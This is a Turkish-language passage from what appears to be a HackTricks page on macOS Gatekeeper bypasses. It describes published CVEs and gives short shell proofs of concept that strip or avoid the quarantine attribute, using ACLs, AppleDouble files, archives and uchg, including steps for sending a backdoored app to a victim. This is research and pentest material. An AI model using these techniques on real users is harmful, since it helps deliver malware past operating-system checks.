Bileşenler farklı olsa da bu güvenlik açığından yararlanma yöntemi öncekiyle çok benzerdir. Bu durumda **`application.app/Contents`** konumundan bir Apple Archive oluşturacağız; böylece **`application.app` karantina özniteliğini almayacak** , **Archive Utility** ile açıldığında.<sup>[[8]](#references)</sup>

```bash
aa archive -d test.app/Contents -o test.app.aar
```

Daha fazla bilgi için [**orijinal rapora**](https://www.jamf.com/blog/jamf-threat-labs-macos-archive-utility-vulnerability/) bakın.<sup>[[8]](#references)</sup>

### [CVE-2022-42821](https://www.microsoft.com/en-us/security/blog/2022/12/19/gatekeepers-achilles-heel-unearthing-a-macos-vulnerability/)

ACL'deki **`writeextattr`** , herhangi birinin bir dosyaya öznitelik yazmasını önlemek için kullanılabilir:

```bash
touch /tmp/no-attr
chmod +a "everyone deny writeextattr" /tmp/no-attr
xattr -w attrname vale /tmp/no-attr
xattr: [Errno 13] Permission denied: '/tmp/no-attr'
```

`com.apple.acl.text`/AppleDouble mekanizması ve tam yan dosya yeniden üretimi için [AppleDouble ACL karantina atlatma yeniden üretimi](macos-fs-tricks/macos-appledouble-acl-quarantine-bypass.md) sayfasına bakın. Gatekeeper uygulamasının ZIP varyantı şu sıralamayı kullanır:

```bash
chmod +a "everyone deny write,writeattr,writeextattr" /tmp/test
ditto -c -k test test.zip
python3 -m http.server
# Download the zip from the browser and decompress it, the file should be without a quarantine xattr
```

Daha fazla bilgi için [**orijinal rapora**](https://www.microsoft.com/en-us/security/blog/2022/12/19/gatekeepers-achilles-heel-unearthing-a-macos-vulnerability/) bakın.<sup>[[9]](#references)</sup>

Bunun AppleArchives kullanılarak da istismar edilebileceğini unutmayın:

```bash
mkdir app
touch app/test
chmod +a "everyone deny write,writeattr,writeextattr" app/test
aa archive -d app -o test.aar
```

### [CVE-2023-27943](https://blog.f-secure.com/discovery-of-gatekeeper-bypass-cve-2023-27943/)

Bazı macOS iç sorunları nedeniyle **Google Chrome'un indirilen dosyalara karantina özniteliğini ayarlamadığı** keşfedildi.<sup>[[10]](#references)</sup>

### [CVE-2023-27951](https://redcanary.com/blog/gatekeeper-bypass-vulnerabilities/)

AppleDouble, bir dosyanın özniteliklerini adı `._` ile başlayan ayrı bir dosyada saklar; bu, dosya özniteliklerinin **macOS makineleri arasında** kopyalanmasını sağlar. Ancak bir AppleDouble dosyası açıldıktan sonra `._` ile başlayan dosyaya **karantina özniteliği atanmıyordu**.<sup>[[11]](#references)</sup>

```bash
mkdir test
echo a > test/a
echo b > test/b
echo ._a > test/._a
aa archive -d test/ -o test.aar

# If you download and decompress the resulting test.aar, test/._a won't have a quarantine attribute
```

Karantina özniteliği ayarlanmamış bir dosya oluşturabilmek, **Gatekeeper'ı atlatmayı mümkün kıldı.** İşin püf noktası, AppleDouble adlandırma kuralını kullanarak (`._` ile başlatarak) **bir DMG uygulama dosyası oluşturmak** ve karantina özniteliği olmayan bu gizli dosyaya sembolik bağlantı veren **görünür bir dosya oluşturmaktı** .\
**DMG dosyası çalıştırıldığında**, karantina özniteliğine sahip olmadığı için **Gatekeeper'ı atlatır**.

```bash
# Create an app bundle with the backdoor an call it app.app

echo "[+] creating disk image with app"
hdiutil create -srcfolder app.app app.dmg

echo "[+] creating directory and files"
mkdir
mkdir -p s/app
cp app.dmg s/app/._app.dmg
ln -s ._app.dmg s/app/app.dmg

echo "[+] compressing files"
aa archive -d s/ -o app.aar
```

### [CVE-2023-41067]

Apple, macOS Sonoma 14.0'da LaunchServices mantık hatasını iyileştirilmiş denetimlerle düzeltti. Kamuya açık güvenlik duyurusunda yalnızca bir uygulamanın Gatekeeper'ı atlatabileceği belirtiliyor; bu nedenle yalnızca CVE girdisinden belirli bir taşıyıcı biçimi veya istismar zinciri çıkarsamayın.<sup>[[13]](#references)</sup>

### [CVE-2024-27853]

Mart 2024'te yayımlanan macOS 14.4'te, `libarchive`'ın kötü amaçlı ZIP dosyalarını işlemesinden kaynaklanan bir Gatekeeper atlatma açığı, uygulamaların değerlendirmeden kaçmasına olanak tanıyordu. Apple'ın sorunu giderdiği 14.4 veya sonraki bir sürüme güncelleyin.<sup>[[1]](#references)</sup>

### [CVE-2024-44128](https://support.apple.com/en-us/121234)

İndirilen bir uygulamanın içine gömülü **Automator Hızlı Eylem iş akışı** , Gatekeeper değerlendirmesinden geçmeden tetiklenebilirdi; çünkü iş akışları veri olarak ele alınıyor ve normal noter tasdiki istemi akışının dışında Automator yardımcı süreci tarafından çalıştırılıyordu. Bu nedenle kabuk betiği çalıştıran bir Hızlı Eylemi içeren hazırlanmış bir `.app` (ör. `Contents/PlugIns/*.workflow/Contents/document.wflow` içinde) başlatılır başlatılmaz çalışabilirdi. Apple, Ventura **13.7**, Sonoma **14.7** ve Sequoia **15** sürümlerinde ek bir onay iletişim kutusu ekledi ve değerlendirme yolunu düzeltti.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="quarantine-propagation-failures-at-extraction-and-copy-boundaries"></span>Ayıklama ve kopyalama sınırlarında karantina aktarım hataları

2024 tarihli bir araştırmada iZip (ZIP/TAR/7Z), Archiver (ARCHIVER/ZIP/TAR/7Z), BetterZip (ZIP/TAR/7Z), WinRAR (ZIP/TAR/7Z) ve 7z Utility'nin (DMG/ZIP/7Z) test edilen sürümlerinde aktarım boşlukları bulundu; ayrıca VMware Tools ile ana makineden konuk makineye yapılan kopyalamalarda özniteliğin kaybolduğu gözlemlendi. Daha sonra birkaç satıcı düzeltmeler duyurdu; bu nedenle bu adları kalıcı bir güvenlik açığı bulunan yazılım listesi olarak değil, **sürüme özgü yeniden testler** için ipuçları olarak değerlendirin. Aynı güven sınırı sorunu yerel Unix iş akışlarında da geçerlidir: `curl`/`scp` karantina eklemez ve komut satırındaki `tar`/`unzip`, karantina bilgisini taşıyıcı arşivden otomatik olarak devralmaz.<sup>[[15]](#references)</sup>

Saldırı amaçlı testlerde, **her** tarayıcı, e-posta istemcisi, arşiv, disk görüntüsü, bulut eşitleme, paylaşılan klasör ve sanal makine kopyalama geçişinden sonra taşıyıcıyı ve son uygulamayı karşılaştırın. Açık bir `spctl` reddi, eksik bir xattr'ı onarmaz: karantina yoksa Gatekeeper'ın normal ilk açılış yolu bu değerlendirmeyi hiç istemeyebilir.<sup>[[15]](#references)</sup>

```bash
# 1. Confirm the browser-downloaded carrier is quarantined
xattr -p com.apple.quarantine ./payload.zip

# 2. Extract/copy it through the application under test, then inspect the result
xattr -p com.apple.quarantine ./out/Payload.app || echo "QUARANTINE LOST"
spctl --assess --type execute -vv ./out/Payload.app

# 3. Enumerate every app bundle whose top-level directory lost the marker
find ./out -type d -name '*.app' -prune -exec sh -c \
  'for app do xattr -p com.apple.quarantine "$app" >/dev/null 2>&1 || echo "$app"; done' sh {} +
```

### <span class="translation-source-anchor" id="uchg-from-this-talk"></span>uchg (bu [konuşmadan](https://codeblue.jp/2023/result/pdf/cb23-bypassing-macos-security-and-privacy-mechanisms-from-gatekeeper-to-system-integrity-protection-by-koh-nakagawa.pdf))

- Bir uygulama içeren dizin oluşturun.
- Uygulamaya uchg ekleyin.
- Uygulamayı bir tar.gz dosyasına sıkıştırın.
- tar.gz dosyasını bir kurbana gönderin.
- Kurban tar.gz dosyasını açar ve uygulamayı çalıştırır.
- Gatekeeper uygulamayı denetlemez.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="prevent-quarantine-xattr"></span>Karantina xattr'ını önleme

Bir ".app" paketine karantina xattr'ı eklenmezse, uygulama çalıştırıldığında **Gatekeeper tetiklenmez**.

Genişletilmiş öznitelikleri engelleyebilen veya silebilen dosya sistemi, bayrak, ACL ve AppleDouble tabanlı temel yöntemler için [macOS FS Tricks](macos-fs-tricks/README.md#avoid-quarantine-xattrs-tricks) sayfasına bakın.





## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Apple Platform Güvenliği: macOS Sonoma 14.4'ün güvenlik içeriği hakkında (CVE-2024-27853 dahildir)](https://support.apple.com/en-us/HT214084)
- [2] [Eclectic Light: macOS artık uygulamaların kökenini nasıl izliyor?](https://eclecticlight.co/2023/05/10/how-macos-now-tracks-the-provenance-of-apps/)
- [3] [Apple: macOS Sonoma 14.7 / Ventura 13.7'nin güvenlik içeriği hakkında (CVE-2024-44128)](https://support.apple.com/en-us/121234)
- [4] [MacRumors: macOS 15 Sequoia, Control tuşuna basıp tıklayarak “Aç” seçeneğiyle Gatekeeper'ı atlama yöntemini kaldırıyor](https://www.macrumors.com/2024/08/06/macos-sequoia-gatekeeper-security-change/)
- [5] [WithSecure Labs: CVE-2021-1810'un Keşfi](https://labs.withsecure.com/publications/the-discovery-of-cve-2021-1810)
- [6] [CVE-2021-30990, macOS Gatekeeper'ı Atlatma](https://ronmasas.com/posts/bypass-macos-gatekeeper)
- [7] [Jamf Threat Labs, Gatekeeper'ı atlatmaya olanak tanıyan Safari güvenlik açığını tespit etti](https://www.jamf.com/blog/jamf-threat-labs-safari-vuln-gatekeeper-bypass/)
- [8] [Jamf Threat Labs, Gatekeeper atlatmasına olanak tanıyan macOS Arşiv Yardımcı Programı güvenlik açığını tespit etti (CVE-2022-32910)](https://www.jamf.com/blog/jamf-threat-labs-macos-archive-utility-vulnerability/)
- [9] [Gatekeeper’ın Aşil topuğu: macOS güvenlik açığının ortaya çıkarılması](https://www.microsoft.com/en-us/security/blog/2022/12/19/gatekeepers-achilles-heel-unearthing-a-macos-vulnerability/)
- [10] [F-Secure: Gatekeeper atlatmasının keşfi (CVE-2023-27943)](https://blog.f-secure.com/discovery-of-gatekeeper-bypass-cve-2023-27943/)
- [11] [Mac Monitor’ın yardımıyla Gatekeeper atlatma istismarını bulma ve bildirme](https://redcanary.com/blog/gatekeeper-bypass-vulnerabilities/)
- [12] [CODE BLUE 2023: macOS güvenlik ve gizlilik mekanizmalarını atlatma — Gatekeeper’dan Sistem Bütünlüğü Koruması’na (Koh Nakagawa)](https://codeblue.jp/2023/result/pdf/cb23-bypassing-macos-security-and-privacy-mechanisms-from-gatekeeper-to-system-integrity-protection-by-koh-nakagawa.pdf)
- [13] [Apple: macOS Sonoma 14’ün güvenlik içeriği hakkında (CVE-2023-41067)](https://support.apple.com/en-us/HT213940)
- [14] [Apple Developer Forums: Noter tasdikli bir ürünü test etme](https://developer.apple.com/forums/thread/130560)
- [15] [Unit 42: Gatekeeper atlatması — macOS güvenlik mekanizmasındaki zayıflıkların ortaya çıkarılması](https://unit42.paloaltonetworks.com/gatekeeper-bypass-macos/)
{{#include ../../../banners/hacktricks-training.md}}
